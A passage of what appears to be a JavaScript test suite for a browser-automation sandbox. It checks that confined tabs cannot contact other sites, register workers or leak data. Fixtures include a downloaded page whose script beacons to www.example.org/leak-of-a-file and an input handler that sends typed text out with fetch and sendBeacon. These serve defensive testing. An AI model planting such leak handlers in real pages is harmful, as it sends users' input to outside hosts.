    const words = 'ä€'.repeat(60_000);
    const html = 'text/html; charset=utf-8';
    x.web.set('/long', { type: html, body: `<title>Long</title><p>${words}</p>` });
    x.web.set('/file', {
      headers: { 'content-disposition': 'attachment; filename="a.html"' },
      body: `<title>File</title><script>new Image().src = '${other}/leak-of-a-file'</script>`,
    });
    x.web.set('/large', { type: html, body: `<title>Large</title>${'a'.repeat(17 * 1024 ** 2)}` });
    const t = await guestTab('/kept', '<title>Kept</title><p>Rates</p>');
    await t.keepTo(`https://${HOST}`);
    await t.page.goto(at('/long'));
    assert.equal(await t.page.evaluate("document.querySelector('p').textContent"), words);
    await assert.rejects(t.page.goto(at('/file')));
    assert.equal(await t.page.title(), 'Long', 'the page stays as it is');
    await assert.rejects(t.page.goto(at('/large')), /ERR_BLOCKED_BY_CLIENT/);
    assert.equal(x.web.hits('www.example.org/leak-of-a-file'), 0);
  });

  test('code-stays: no worker of a site begins where a page can be kept, and beside one that pages share none is', async () => {
    x.web.set('/worker.js', { type: 'text/javascript', body: 'addEventListener("fetch", () => undefined);' });
    const begins = `(async () => {
      const at = { scope: '/shares' };
      await ServiceWorkerContainer.prototype.register.call(navigator.serviceWorker, '/worker.js', at);
      await navigator.serviceWorker.register('/worker.js', at);
      return (await navigator.serviceWorker.getRegistrations()).length;
    })()`;
    const guest = await guestTab('/shares', '<title>Shares</title><p>Rates</p>');
    assert.equal(await guest.page.evaluate(begins), 0);
    await guest.keepTo(`https://${HOST}`);
    const beside = await guestTab('/beside', '<title>Beside</title><p>Rates</p>');
    assert.ok((await guest.others()).includes(beside.name), 'Chrome does not name the page beside it');
    await beside.page.close();
    assert.ok(!(await guest.others()).includes(beside.name), 'a page that is closed is still named');
    x.web.set('/shared.js', {
      type: 'text/javascript',
      body: 'onconnect = (e) => e.ports[0].postMessage(1);',
    });
    const shares = await guestTab('/shared', '<title>Shared</title><p>Rates</p>', 'run_2');
    await shares.page.evaluate(
      `new Promise((ok) => { (window.w = new SharedWorker('/shared.js')).port.onmessage = () => ok(1); })`,
    );
    await assert.rejects(shares.keepTo(`https://${HOST}`), codeIs('policy_blocked'));
    await chrome.endPublic('run_2');
    const own = await tab('/shares');
    assert.equal(await own.page.evaluate(begins), 1);
    await assert.rejects(own.keepTo(`https://${HOST}`), codeIs('policy_blocked'));
    await own.page.evaluate(
      'navigator.serviceWorker.getRegistrations().then((all) => Promise.all(all.map((r) => r.unregister())))',
    );
  });

  test('learned.within: a script of the page reaches no other site while code fills it in, and the next page does again', async () => {
    const [own, other] = [`https://${HOST}`, 'https://www.example.org'];
    const sends = `fetch('${other}/way', { mode: 'no-cors' }).catch(() => 0)`;
    x.web.set('www.example.org/way', { body: 'taken' });
    const t = await guestTab(
      '/way',
      `<label>Where to <input oninput="${sends}; navigator.sendBeacon('${other}/way', 'x')"></label>`,
    );
    await t.keepWithin(own);
    const s = await t.snapshot();
    const ref = refOf(t, 'textbox', 'Where to');
    await act(t, s.snapshotId, { kind: 'type', ref, text: 'Lisbon', replace: true });
    await t.page.evaluate(sends);
    assert.equal(x.web.hits('www.example.org/way'), 0);
    await t.letOut();
    await t.open(at('/way'));
    await t.page.evaluate(sends);
    assert.equal(x.web.hits('www.example.org/way'), 1);
  });

  test('learned.live_fields: a field is read as it is at this moment, and not as it was at the last look', async () => {
    const t = await tab(
      '/hover',
      `<form action="/found"><label>Where to <input id=w></label><button onmouseover="w.value='Porto'">Search</button></form>`,
    );
    const { snapshotId } = await t.snapshot();
    const at = { snapshotId, ref: refOf(t, 'textbox', 'Where to') };
    await t.page.evaluate(`document.querySelector('input').value = 'Lisbon'`);
    assert.equal(await t.text(at), '', 'the last look says nothing of it');
    assert.equal((await t.textNow(at)).text, 'Lisbon');
    await t.page.hover('button');
    assert.equal((await t.textNow(at)).text, 'Porto');
    await t.page.evaluate(`document.querySelector('input').remove()`);
    await assert.rejects(t.textNow(at), codeIs('stale_reference'));
  });
});
